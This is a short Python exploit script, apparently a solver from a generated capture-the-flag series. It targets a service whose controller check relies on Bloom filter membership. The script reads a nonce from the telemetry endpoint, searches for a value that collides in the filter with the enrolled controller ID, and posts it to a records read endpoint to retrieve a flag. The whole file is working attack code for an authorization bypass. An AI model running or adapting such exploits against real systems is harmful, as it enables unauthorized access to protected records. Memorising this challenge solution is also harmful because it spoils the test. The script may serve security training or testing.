#!/usr/bin/env python3
"""Generation 21: Bloom filter false positive treated as exact controller membership."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    base = base_url.rstrip("/")
    with urllib.request.urlopen(base + f"/api/v1/records/{record_id}/telemetry", timeout=5) as response:
        nonce = json.load(response)["meter_nonce"]
    tag = nonce % 997
    enrolled = 1_000_001 + nonce % 1_000_000
    def bits(value):
        return {(value * a + nonce * b) & 63 for a,b in ((17,3),(29,7),(43,11))}
    wanted = bits(enrolled)
    candidate = next(value for value in range(1_000_001)
                     if value != enrolled and bits(value) <= wanted)
    options = {"role":"bloom_controller","meter_tag":tag,
               "controller_id":candidate}
    request = urllib.request.Request(
        base + f"/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(),
        headers={"Content-Type": "application/json"}, method="POST")
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
